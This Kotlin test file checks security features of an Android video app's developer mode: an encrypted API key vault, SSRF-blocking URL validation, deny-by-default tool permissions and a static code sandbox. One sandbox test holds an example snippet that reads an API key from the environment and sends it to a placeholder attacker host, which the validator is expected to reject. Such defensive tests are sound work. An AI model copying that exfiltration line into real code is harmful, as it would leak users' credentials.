package com.example

import androidx.test.core.app.ApplicationProvider
import com.example.motionlab.model.*
import com.example.motionlab.service.*
import kotlinx.coroutines.runBlocking
import org.json.JSONObject
import org.junit.Assert.*
import org.junit.Before
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config

/**
 * Comprehensive Phase 14 QA verification suite for MOTIONLAB AI Developer Mode:
 * - Encrypted API Key Vault (AES-256-GCM round-trip, masking, rotation, deletion)
 * - Endpoint Security Validator (HTTPS, metadata/SSRF block, bare homepage rejection, rate limits, secret redaction)
 * - External LLM Client (Anthropic Messages vs. OpenAI-compatible payloads, model & response parsers, honest missing-key check)
 * - External Voice Client (ElevenLabs, Cartesia, Google, OpenAI, PlayHT, Custom validation & voice clone plan gating)
 * - MCP Client (deny-by-default tool permissions, JSON-RPC 2.0 tools/list parsing)
 * - Multi-Agent Orchestrator (scene JSON parsing, selective narration replacement)
 * - Code Bridge Sandbox (unsafe code rejection & safe Remotion scene extraction)
 */
@RunWith(RobolectricTestRunner::class)
@Config(sdk = [34])
class DeveloperEnvironmentTest {

  private lateinit var context: android.content.Context
  private lateinit var keyVault: SecureKeyVault
  private lateinit var gemini: GeminiAiService
  private lateinit var tts: RealTtsEngine
  private lateinit var llmClient: ExternalLlmClient
  private lateinit var voiceClient: ExternalVoiceClient
  private lateinit var mcpClient: McpClient
  private lateinit var orchestrator: AgentOrchestratorService
  private lateinit var codeBridge: CodeBridgeService

  @Before
  fun setup() {
    context = ApplicationProvider.getApplicationContext()
    keyVault = SecureKeyVault(context)
    gemini = GeminiAiService()
    tts = RealTtsEngine(context)
    llmClient = ExternalLlmClient(keyVault = keyVault, geminiAi = gemini)
    voiceClient = ExternalVoiceClient(appContext = context, keyVault = keyVault, localTtsEngine = tts)
    mcpClient = McpClient(keyVault = keyVault)
    orchestrator = AgentOrchestratorService(
      llmClient = llmClient,
      voiceClient = voiceClient,
      qualityInspector = QualityInspectorService()
    )
    codeBridge = CodeBridgeService(gemini)
  }

  @Test
  fun testSecureKeyVaultEncryptDecryptMaskRotateDelete() {
    val testSecret = "demo-anth-9876543210-secret-token"
    val stored = keyVault.storeKey("vault_anthropic_test", testSecret, "Anthropic Test")
    assertTrue("Key should store cleanly", stored)
    assertTrue(keyVault.hasKey("vault_anthropic_test"))

    // Round-trip decryption matches
    assertEquals(testSecret, keyVault.getKey("vault_anthropic_test"))

    // Mask never exposes full secret
    val mask = keyVault.getMaskedPreview("vault_anthropic_test")
    assertFalse("Masked preview must not equal raw secret", mask == testSecret)
    assertTrue("Masked preview should contain masking dots", mask.contains("••••"))
    assertTrue("Masked preview should keep last 4 chars", mask.endsWith("oken"))

    // Metadata list contains only masked preview, never raw key
    val metadata = keyVault.listStoredEntries()
    val entry = metadata.firstOrNull { it.vaultKeyId == "vault_anthropic_test" }
    assertNotNull(entry)
    assertEquals(mask, entry?.maskedPreview)

    // Key rotation updates ciphertext and value
    val rotated = "demo-anth-rotated-key-9999"
    assertTrue(keyVault.storeKey("vault_anthropic_test", rotated, "Anthropic Rotated"))
    assertEquals(rotated, keyVault.getKey("vault_anthropic_test"))

    // Deletion wipes stored key completely
    keyVault.deleteKey("vault_anthropic_test")
    assertFalse(keyVault.hasKey("vault_anthropic_test"))
    assertNull(keyVault.getKey("vault_anthropic_test"))
  }

  @Test
  fun testEndpointSecurityValidatorAndRedaction() {
    // Valid HTTPS cloud URL
    val validCloud = EndpointSecurityValidator.validateApiBaseUrl("https://api.anthropic.com")
    assertTrue(validCloud.isValid)

    // Plain HTTP blocked for cloud endpoints
    val httpCloud = EndpointSecurityValidator.validateApiBaseUrl("http://api.openai.com/v1")
    assertFalse(httpCloud.isValid)

    // Cloud metadata IP always blocked even with local dev enabled
    val metadataIp = EndpointSecurityValidator.validateApiBaseUrl(
      "http://169.254.169.254/latest/meta-data",
      allowLocalHttp = true
    )
    assertFalse(metadataIp.isValid)

    // Localhost blocked by default, allowed ONLY with explicit local opt-in
    val localBlocked = EndpointSecurityValidator.validateApiBaseUrl("http://127.0.0.1:11434/v1", allowLocalHttp = false)
    assertFalse(localBlocked.isValid)
    val localAllowed = EndpointSecurityValidator.validateApiBaseUrl("http://127.0.0.1:11434/v1", allowLocalHttp = true)
    assertTrue(localAllowed.isValid)

    // Bare website homepage with no API path rejected when requireApiPath = true (e.g. Custom Voice API)
    val bareSite = EndpointSecurityValidator.validateApiBaseUrl("https://myvoiceprovider.com", requireApiPath = true)
    assertFalse("Bare website homepage must be rejected for custom API endpoints", bareSite.isValid)
    val customApi = EndpointSecurityValidator.validateApiBaseUrl("https://myvoiceprovider.com/api/v1/tts", requireApiPath = true)
    assertTrue(customApi.isValid)

    // Rate limiting allows up to limit then denies
    val bucket = "test_bucket_${System.nanoTime()}"
    assertTrue(EndpointSecurityValidator.checkRateLimit(bucket, maxCallsPerMinute = 2))
    assertTrue(EndpointSecurityValidator.checkRateLimit(bucket, maxCallsPerMinute = 2))
    assertFalse(EndpointSecurityValidator.checkRateLimit(bucket, maxCallsPerMinute = 2))

    // Secret redaction removes explicit keys and bearer tokens
    val leak = "Auth failed with Bearer demo_secret_value_abc1234567890"
    val safe = EndpointSecurityValidator.redactSecrets(leak, listOf("demo_secret_value_abc1234567890"))
    assertFalse(safe.contains("demo_secret_value_abc1234567890"))
    assertTrue(safe.contains("[REDACTED]"))
  }

  @Test
  fun testExternalLlmClientProtocolPayloadsAndParsers() = runBlocking {
    // 1. Anthropic Messages API payload
    val (anthUrl, anthJson) = llmClient.buildChatRequestPayload(
      baseUrl = "https://api.anthropic.com",
      protocol = LlmProtocol.ANTHROPIC,
      modelId = "claude-sonnet-4-20250514",
      systemPrompt = "You are a Remotion expert.",
      messages = listOf("user" to "Create an intro scene"),
      maxTokens = 1024
    )
    assertEquals("https://api.anthropic.com/v1/messages", anthUrl)
    assertEquals("claude-sonnet-4-20250514", anthJson.getString("model"))
    assertEquals("You are a Remotion expert.", anthJson.getString("system"))
    assertEquals(1, anthJson.getJSONArray("messages").length())

    // 2. OpenAI-compatible payload
    val (oaiUrl, oaiJson) = llmClient.buildChatRequestPayload(
      baseUrl = "https://api.openai.com/v1",
      protocol = LlmProtocol.OPENAI_COMPATIBLE,
      modelId = "gpt-4o",
      systemPrompt = "Script expert",
      messages = listOf("user" to "Write a Bangla script"),
      maxTokens = 512
    )
    assertEquals("https://api.openai.com/v1/chat/completions", oaiUrl)
    assertEquals(2, oaiJson.getJSONArray("messages").length()) // system + user

    // 3. Model discovery parsing (Anthropic & OpenAI data arrays)
    val discovered = llmClient.parseModelIdsFromResponse(
      """{"data":[{"id":"claude-sonnet-4-20250514"},{"id":"claude-3-5-haiku-20241022"}]}""",
      LlmProtocol.ANTHROPIC
    )
    assertEquals(listOf("claude-sonnet-4-20250514", "claude-3-5-haiku-20241022"), discovered)

    // 4. Chat response parsing for Anthropic & OpenAI
    val (anthText, anthUsage) = llmClient.parseChatResponse(
      """{"content":[{"type":"text","text":"Hello from Claude"}],"usage":{"input_tokens":12,"output_tokens":8}}""",
      LlmProtocol.ANTHROPIC
    )
    assertEquals("Hello from Claude", anthText)
    assertTrue("Expected Anthropic token usage, got: $anthUsage", anthUsage.contains("in: 12"))

    val (oaiText, oaiUsage) = llmClient.parseChatResponse(
      """{"choices":[{"message":{"content":"অবশ্যই! স্ক্রিপ্ট তৈরি হয়েছে।"}}],"usage":{"prompt_tokens":10,"completion_tokens":15,"total_tokens":25}}""",
      LlmProtocol.OPENAI_COMPATIBLE
    )
    assertEquals("অবশ্যই! স্ক্রিপ্ট তৈরি হয়েছে।", oaiText)
    assertTrue("Expected OpenAI token usage, got: $oaiUsage", oaiUsage.contains("25 tokens"))

    // 5. Missing API key fails honestly without returning fake success
    val unconfiguredOpenAi = ExternalAiProvider(
      id = "test_oai_no_key",
      name = "OpenAI",
      protocol = LlmProtocol.OPENAI_COMPATIBLE,
      baseUrl = "https://api.openai.com/v1",
      authMethod = AuthMethod.BEARER_TOKEN,
      vaultKeyId = "missing_key_id_xyz"
    )
    val testRes = llmClient.testConnectionAndDiscoverModels(unconfiguredOpenAi)
    assertFalse("Must not report connected when API key is missing", testRes.success)
    assertTrue(testRes.message.contains("API key", ignoreCase = true))
  }

  @Test
  fun testExternalVoiceClientValidationAndCloningGating() = runBlocking {
    // 1. Bare website homepage rejected for Custom Voice API
    val badCustom = VoiceProviderConfig(
      id = "voice_custom_bad",
      name = "Bad Custom",
      type = VoiceProviderType.CUSTOM,
      baseUrl = "https://example.com",
      endpointPath = "",
      vaultKeyId = "vault_custom_test"
    )
    val customRes = voiceClient.testConnection(badCustom)
    assertFalse(customRes.success)
    assertTrue(
      "Should reject bare homepage without API endpoint path",
      customRes.message.contains("path", ignoreCase = true) || customRes.message.contains("endpoint", ignoreCase = true)
    )

    // 2. Cartesia without API key fails honestly (does not return fabricated voices)
    val cartesiaNoKey = VoiceProviderConfig(
      id = "voice_cartesia_test",
      name = "Cartesia",
      type = VoiceProviderType.CARTESIA,
      baseUrl = VoiceProviderType.CARTESIA.defaultBaseUrl,
      vaultKeyId = "missing_cartesia_key"
    )
    val cartesiaRes = voiceClient.testConnection(cartesiaNoKey)
    assertFalse(cartesiaRes.success)
    assertTrue(cartesiaRes.voices.isEmpty())

    // 3. Voice cloning strictly denied for providers that don't support cloning (e.g. OpenAI Audio)
    val openAiAudio = VoiceProviderConfig(
      id = "voice_openai_test",
      name = "OpenAI Audio",
      type = VoiceProviderType.OPENAI_AUDIO,
      baseUrl = VoiceProviderType.OPENAI_AUDIO.defaultBaseUrl,
      vaultKeyId = "vault_oai_voice"
    )
    val cloneResult = voiceClient.cloneVoice(
      config = openAiAudio,
      voiceName = "Test Clone",
      description = "Sample",
      sampleAudioFile = java.io.File(context.cacheDir, "dummy.wav").apply { writeBytes(ByteArray(128)) }
    )
    assertTrue("OpenAI Audio must not fake voice cloning", cloneResult.isFailure)

    // 4. On-device Android TTS fallback reports honest local readiness
    val localTts = VoiceProviderConfig(
      id = "voice_local",
      name = "On-Device TTS",
      type = VoiceProviderType.ANDROID_LOCAL_TTS,
      baseUrl = VoiceProviderType.ANDROID_LOCAL_TTS.defaultBaseUrl
    )
    val localRes = voiceClient.testConnection(localTts)
    assertTrue(localRes.success)
    assertTrue(localRes.voices.isNotEmpty())
  }

  @Test
  fun testMcpClientDenyByDefaultPermissionsAndParser() = runBlocking {
    // Disabled server is blocked immediately
    val disabledServer = McpServerConfig(
      id = "mcp_1",
      name = "Local MCP",
      serverUrl = "http://127.0.0.1:8787/mcp",
      allowLocalHttp = true,
      enabled = false,
      discoveredTools = listOf(McpToolInfo(name = "list_files", description = "List")),
      grantedPermissions = setOf(ToolPermission.READ_PROJECT)
    )
    val disabledCall = mcpClient.callTool(
      server = disabledServer,
      toolName = "list_files",
      argumentsJson = JSONObject(),
      requiredPermission = ToolPermission.READ_PROJECT
    )
    assertFalse(disabledCall.success)
    assertTrue(disabledCall.error?.contains("disabled", ignoreCase = true) == true)

    // Enabled server blocks unapproved tool & missing permission (deny-by-default)
    val restrictedServer = disabledServer.copy(
      enabled = true,
      discoveredTools = listOf(McpToolInfo(name = "list_files", description = "List")),
      grantedPermissions = setOf(ToolPermission.READ_PROJECT)
    )
    val unapprovedTool = mcpClient.callTool(
      server = restrictedServer,
      toolName = "delete_all_files",
      argumentsJson = JSONObject(),
      requiredPermission = ToolPermission.READ_PROJECT
    )
    assertFalse(unapprovedTool.success)

    val deniedPerm = mcpClient.callTool(
      server = restrictedServer,
      toolName = "list_files",
      argumentsJson = JSONObject(),
      requiredPermission = ToolPermission.MODIFY_PROJECT_FILES
    )
    assertFalse(deniedPerm.success)
    assertTrue(deniedPerm.error?.contains("permission", ignoreCase = true) == true)

    // JSON-RPC 2.0 tools/list parser
    val parsedTools = mcpClient.parseToolsList(
      """{"jsonrpc":"2.0","id":1,"result":{"tools":[{"name":"inspect_timeline","description":"Reads timeline clips"},{"name":"render_preview","description":"Renders a frame"}]}}"""
    )
    assertEquals(2, parsedTools.size)
    assertEquals("inspect_timeline", parsedTools[0].name)
    assertEquals("render_preview", parsedTools[1].name)
  }

  @Test
  fun testOrchestratorSceneParserAndSelectiveNarrationReplacement() = runBlocking {
    // 1. Parse markdown-fenced JSON from any external LLM
    val rawJson = """
      ```json
      {
        "projectTitle": "Dhaka Tech Reel",
        "scenes": [
          {
            "sceneNumber": 1,
            "title": "Opening Hook",
            "visualDescription": "Skyline sunrise",
            "voiceoverScript": "Welcome to Dhaka tech revolution.",
            "durationSec": 5,
            "headlineText": "DHAKA TECH",
            "cameraMovement": "Dolly In",
            "mood": "Energetic",
            "visualTheme": "tech"
          },
          {
            "sceneNumber": 2,
            "title": "Closing CTA",
            "visualDescription": "Studio monitor",
            "voiceoverScript": "Build faster with MotionLab AI.",
            "durationSec": 5,
            "headlineText": "BUILD FASTER",
            "cameraMovement": "Pan Right",
            "mood": "Inspiring",
            "visualTheme": "studio"
          }
        ]
      }
      ```
    """.trimIndent()

    val (title, scenes) = orchestrator.parseScenesFromJsonText(rawJson, "Fallback Topic")
    assertEquals("Dhaka Tech Reel", title)
    assertEquals(2, scenes.size)
    assertEquals("Opening Hook", scenes[0].title)
    assertEquals("Closing CTA", scenes[1].title)

    // 2. Selective narration replacement fails honestly (no crash, no fake audio) when selected external provider lacks an API key
    val baseProject = MotionLabProject.createEmpty(id = "test_narration_proj", title = "Test Narration Project")
    val unconfiguredVoiceProv = VoiceProviderConfig(
      id = "voice_elevenlabs_unconfigured",
      name = "ElevenLabs",
      type = VoiceProviderType.ELEVENLABS,
      baseUrl = VoiceProviderType.ELEVENLABS.defaultBaseUrl,
      vaultKeyId = "missing_el_key_for_test"
    )
    val result = orchestrator.regenerateNarrationOnly(
      project = baseProject,
      newScriptText = "First narration line. Second narration line.",
      voiceProvider = unconfiguredVoiceProv,
      voiceId = "21m00Tcm4TlvDq8ikWAM",
      voiceName = "Rachel",
      voiceModelId = "eleven_multilingual_v2",
      params = VoiceGenerationParams(speed = 1.0f)
    )
    assertTrue("Must return honest failure when voice provider key is missing", result.isFailure)
  }

  @Test
  fun testCodeBridgeSandboxValidationAndSafety() {
    val safeCode = codeBridge.getSampleRemotionCode()
    val safeResult = codeBridge.validateCodeStatic(safeCode, CodeFramework.REMOTION_REACT)
    assertTrue("Sample Remotion template should pass static sandbox validation", safeResult.isValid)
    assertTrue(safeResult.securityCheckPassed)

    val unsafeCode = """
      export const BadComp = () => {
        const secret = process.env.API_KEY;
        fetch("https://evil.example/steal?k=" + secret);
        eval("alert(1)");
        return null;
      };
    """.trimIndent()
    val unsafeResult = codeBridge.validateCodeStatic(unsafeCode, CodeFramework.REMOTION_REACT)
    assertFalse("Unsafe code with eval/fetch/process.env must be blocked", unsafeResult.isValid)
    assertFalse(unsafeResult.securityCheckPassed)
    assertNotNull(unsafeResult.error)
  }

  @Test
  fun testSharedGoogleAuthOneTimeReuseIncrementalScopeAndIndependence() {
    val authMgr = com.example.motionlab.firebase.SharedGoogleAuthManager(
      appContext = context,
      firebaseAuth = null
    )

    // 1. Startup never forces Google login
    assertFalse(authMgr.isSignedIn())
    assertNull("No login modal should be open at startup", authMgr.session.value.pendingRequest)

    // 2. API-key vault works completely independently even when Google is disconnected
    assertTrue(keyVault.storeKey("vault_independent_test", "demo-independent-key-1234", "Anthropic"))
    assertEquals("demo-independent-key-1234", keyVault.getKey("vault_independent_test"))

    // 3. First Google-dependent feature triggers shared login modal; cancelling restores cleanly
    var cloudActionRan = false
    var cancelledCalled = false
    authMgr.requestAuthIfNeeded(
      featureName = "Cloud Project Sync",
      reason = "Sync projects",
      requiredScope = com.example.motionlab.firebase.GoogleOAuthScope.CLOUD_SYNC,
      onCancelled = { cancelledCalled = true },
      onAuthorized = { cloudActionRan = true }
    )
    assertNotNull(authMgr.session.value.pendingRequest)
    assertFalse(authMgr.session.value.pendingRequest!!.isIncrementalScopeOnly)
    assertFalse(cloudActionRan)

    authMgr.cancelPendingRequest()
    assertTrue(cancelledCalled)
    assertNull(authMgr.session.value.pendingRequest)

    // 4. After one-time sign-in, multiple Google-dependent features reuse the session immediately without prompting again
    authMgr.setTestSessionState(uid = "uid_creator_1", email = "creator@example.com", displayName = "Creator")
    assertTrue(authMgr.isSignedIn())

    var featureARan = false
    var featureBRan = false
    authMgr.requestAuthIfNeeded("Cloud Project Sync", "Sync", com.example.motionlab.firebase.GoogleOAuthScope.CLOUD_SYNC) {
      featureARan = true
    }
    authMgr.requestAuthIfNeeded("Developer Cloud Sync", "Sync dev", com.example.motionlab.firebase.GoogleOAuthScope.CLOUD_SYNC) {
      featureBRan = true
    }
    assertTrue("Feature A should run immediately on shared session", featureARan)
    assertTrue("Feature B should reuse shared session without prompting again", featureBRan)
    assertNull("No login modal should appear when session already has scope", authMgr.session.value.pendingRequest)

    // 5. Additional scope requests ONLY incremental permission (never full re-login)
    var driveBackupRan = false
    authMgr.requestAuthIfNeeded(
      featureName = "Google Drive Backup",
      reason = "Export to Drive",
      requiredScope = com.example.motionlab.firebase.GoogleOAuthScope.GOOGLE_DRIVE_BACKUP
    ) {
      driveBackupRan = true
    }
    val incReq = authMgr.session.value.pendingRequest
    assertNotNull(incReq)
    assertTrue("Must request ONLY incremental scope, not full sign-in", incReq!!.isIncrementalScopeOnly)
    assertFalse(driveBackupRan)

    authMgr.approveIncrementalScope()
    assertTrue("Callback must run after incremental scope approval", driveBackupRan)
    assertTrue(authMgr.hasScope(com.example.motionlab.firebase.GoogleOAuthScope.GOOGLE_DRIVE_BACKUP))
    assertNull(authMgr.session.value.pendingRequest)

    // 6. Disconnecting clears Google session while leaving API-key vault untouched
    authMgr.setTestSessionState(uid = null)
    assertFalse(authMgr.isSignedIn())
    assertEquals("API keys must remain intact after Google disconnect", "demo-independent-key-1234", keyVault.getKey("vault_independent_test"))
    keyVault.deleteKey("vault_independent_test")
  }
}
